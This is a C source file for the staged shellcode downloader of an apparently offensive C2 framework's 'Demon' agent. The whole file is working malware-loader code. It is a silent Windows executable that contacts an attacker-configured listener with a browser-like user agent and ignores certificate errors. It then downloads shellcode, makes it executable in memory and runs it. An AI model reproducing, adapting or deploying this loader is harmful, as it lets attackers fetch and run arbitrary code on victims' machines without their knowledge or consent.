/**
 * @file MainStager.c
 * @brief Staged shellcode downloader stager for the Demon agent.
 *
 * This template is compiled as the Windows Shellcode Staged payload format.
 * It is a minimal Windows EXE that connects to the listener at run time,
 * downloads the full Demon shellcode payload over HTTP(S), allocates executable
 * memory, copies the shellcode into it, and transfers control to it.
 *
 * The builder injects the following preprocessor defines at compile time:
 *   STAGER_HOST      = {0xNN, ...}  — null-terminated C string: listener hostname
 *   STAGER_HOST_LEN  = N            — byte length of host string, excluding NUL
 *   STAGER_PORT      = NNNN         — TCP port (INTERNET_PORT)
 *   STAGER_URI       = {0xNN, ...}  — null-terminated C string: request URI path
 *   STAGER_URI_LEN   = N            — byte length of URI string, excluding NUL
 *   STAGER_SECURE    = 0 or 1       — 1 = HTTPS, 0 = HTTP
 *
 * Compile flags (MinGW cross-compiler):
 *   -mwindows -lwininet
 *   -e WinMain  (x64)  or  -e _WinMain  (x86)
 *
 * No CRT, no debug output, no error dialogs.  On any failure the process
 * returns a non-zero exit code and exits silently.
 */

#include <windows.h>
#include <wininet.h>

/* Maximum number of bytes to download (16 MiB). */
#define STAGER_MAX_PAYLOAD_BYTES (16UL * 1024UL * 1024UL)

/* Listener connection parameters injected by the builder.
 *
 * 注意：变量名必须带 g_stager_ 前缀。windows.h 会间接包含 winsock.h，而
 * winsock.h 把 s_host / s_net / s_port 等老 BSD 兼容字段名定义成宏
 * （s_host 展开为 S_un.S_un_b.s_b2）。若这里直接用 s_host 作变量名，
 * 预处理器会把声明改写成对结构体字段的引用，编译报
 * "expected '=', ',', ';' ... before '.' token"。 */
static const CHAR g_stager_host[] = STAGER_HOST;
static const CHAR g_stager_uri[]  = STAGER_URI;

/**
 * WinMain — entry point.
 *
 * Opens an internet session, connects to the listener host, issues a GET request
 * for the stage-1 shellcode payload, downloads it into an RW allocation,
 * then changes the region to RX and executes it.
 */
INT WINAPI WinMain(
    HINSTANCE hInstance,
    HINSTANCE hPrevInstance,
    LPSTR     lpCmdLine,
    INT       nShowCmd )
{
    HINTERNET hInternet = NULL;
    HINTERNET hConnect  = NULL;
    HINTERNET hRequest  = NULL;
    LPVOID    pPayload  = NULL;
    DWORD     dwTotal   = 0;
    DWORD     dwRead    = 0;
    DWORD     dwOldProt = 0;
    DWORD     dwFlags   = 0;
    WCHAR     wHost[256];
    WCHAR     wUri[256];

    /* Convert host and URI from narrow to wide for WinINet. */
    if ( 0 == MultiByteToWideChar( CP_ACP, 0, g_stager_host, -1, wHost, 256 ) )
        return 1;
    if ( 0 == MultiByteToWideChar( CP_ACP, 0, g_stager_uri, -1, wUri, 256 ) )
        return 1;

    hInternet = InternetOpenW( L"Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0 );
    if ( !hInternet )
        return 1;

    hConnect = InternetConnectW(
        hInternet,
        wHost,
        (INTERNET_PORT)STAGER_PORT,
        NULL, NULL,
        INTERNET_SERVICE_HTTP,
        0, 0 );
    if ( !hConnect )
        goto cleanup;

    dwFlags = INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD;
#if STAGER_SECURE
    dwFlags |= INTERNET_FLAG_SECURE
             | INTERNET_FLAG_IGNORE_CERT_DATE_INVALID
             | INTERNET_FLAG_IGNORE_CERT_CN_INVALID;
#endif

    hRequest = HttpOpenRequestW(
        hConnect,
        L"GET",
        wUri,
        NULL, NULL, NULL,
        dwFlags, 0 );
    if ( !hRequest )
        goto cleanup;

    if ( !HttpSendRequestW( hRequest, NULL, 0, NULL, 0 ) )
        goto cleanup;

    /* Allocate a writable buffer for the incoming payload. */
    pPayload = VirtualAlloc( NULL, STAGER_MAX_PAYLOAD_BYTES, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE );
    if ( !pPayload )
        goto cleanup;

    /* Stream the response body into the buffer. */
    while ( InternetReadFile( hRequest,
                              (LPBYTE)pPayload + dwTotal,
                              4096,
                              &dwRead ) && dwRead > 0 )
    {
        dwTotal += dwRead;
        if ( dwTotal >= STAGER_MAX_PAYLOAD_BYTES )
            break;
    }

    if ( dwTotal == 0 )
        goto cleanup;

    /* Re-protect as executable and hand off to the shellcode. */
    if ( !VirtualProtect( pPayload, dwTotal, PAGE_EXECUTE_READ, &dwOldProt ) )
        goto cleanup;

    ( (void (*)()) pPayload )();

cleanup:
    if ( hRequest  ) InternetCloseHandle( hRequest  );
    if ( hConnect  ) InternetCloseHandle( hConnect  );
    if ( hInternet ) InternetCloseHandle( hInternet );
    return 0;
}
